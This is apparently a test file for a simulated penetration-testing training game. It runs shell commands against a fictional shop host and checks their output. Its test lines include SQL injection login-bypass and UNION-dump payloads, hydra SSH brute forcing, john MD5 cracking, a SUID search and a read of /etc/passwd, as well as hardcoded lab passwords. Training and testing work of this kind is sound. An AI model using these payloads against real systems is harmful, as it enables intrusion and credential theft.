import initSqlJs from '../node_modules/sql.js/dist/sql-wasm.js';
import fs from 'node:fs';
import { setSQL } from '../src/engine/web.js';
const SQL = await initSqlJs({
  locateFile: () => '../node_modules/sql.js/dist/sql-wasm.wasm',
  wasmBinary: fs.readFileSync(new URL('../node_modules/sql.js/dist/sql-wasm.wasm', import.meta.url)),
});
setSQL(SQL);
const { newWorld, attacker, shopHost, detectors, mkFlag } = await import('../src/engine/kit.js');
const { Shell } = await import('../src/engine/shell.js');
const { strip } = await import('../src/engine/util.js');

const w = newWorld({ speed: 0.01 });
const you = attacker(w);
const flag = mkFlag();
shopHost(w, {
  site: { users: [{ name: 'admin', pass: 'autumn2025', role: 'admin' }], secret: flag },
  users: { deploy: { pass: 'football1', groups: ['sudo'] } },
});
detectors(w);

const sh = new Shell(w, you, 'learner', {});
let out = '';
const io = {
  out: (s) => (out += s),
  prompt: async (t, h) => (t.includes('password') ? 'football1' : null),
  clear: () => {},
  edit: () => {},
};
async function run(line) {
  out = '';
  await sh.exec(line, io);
  return strip(out);
}

const tests = [];
const t = async (name, line, re) => {
  const o = await run(line);
  const ok = re.test(o);
  tests.push([ok, name]);
  if (!ok) console.log(`\n--- FAIL ${name}: ${line}\n${o.slice(0, 400)}`);
};

await t('whoami', 'whoami', /learner/);
await t('nmap finds ssh+http', 'nmap -sV shop.tayri.lab', /22\/tcp.*open.*OpenSSH[\s\S]*80\/tcp.*open/);
await t('curl shop', 'curl -s http://shop.tayri.lab/', /Tayri Gear/);
await t(
  'sqli union login bypass',
  `curl -s -i -d "user=admin' -- -&pass=x" http://shop.tayri.lab/login`,
  /302|Location/,
);
await t(
  'sqli dump via products',
  `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`,
  /autumn2025|[a-f0-9]{32}/,
);
await t('pipe grep wc', 'cat /usr/share/wordlists/common.txt | grep autumn | head -3', /autumn/);
await t(
  'hydra ssh',
  'hydra -l deploy -P /usr/share/wordlists/common.txt ssh://shop.tayri.lab',
  /login: deploy.*password: football1/s,
);
await t('ssh with command', 'ssh deploy@shop.tayri.lab id', /uid=100.*deploy/);
await t(
  'john cracks md5',
  'echo "admin:' +
    'autumn2025'.replace(/./g, '') +
    '" > /dev/null; printf "admin:%s\\n" $(echo -n autumn2025 | md5sum | cut -d" " -f1) > /tmp/h.txt; john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt /tmp/h.txt',
  /autumn2025/,
);
await t('base64 roundtrip', 'echo -n hello | base64 | base64 -d', /hello/);
await t('find suid', 'find / -perm -4000 2>/dev/null | head', /sudo|passwd/);
await t('redirect and read', 'echo "secret note" > /tmp/n.txt && cat /tmp/n.txt', /secret note/);
await t('awk passwd', "awk -F: '{print $1}' /etc/passwd | grep root", /root/);
await t('ufw needs root', 'ufw status', /root|sudo/i);
await t('sudo ufw status', 'sudo ufw status', /Status:/);
// the learner's own machine has no SSH server, so log in to the shop first
await run('ssh deploy@shop.tayri.lab');
await t('sshd_config before the edit', 'grep ^PermitRootLogin /etc/ssh/sshd_config', /PermitRootLogin yes/);
await t(
  'sed edit sshd',
  `sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config && grep PermitRootLogin /etc/ssh/sshd_config`,
  /PermitRootLogin no/,
);

const pass = tests.filter((x) => x[0]).length;
console.log(`\n${pass}/${tests.length} engine checks passed`);
process.exit(pass === tests.length ? 0 : 1);
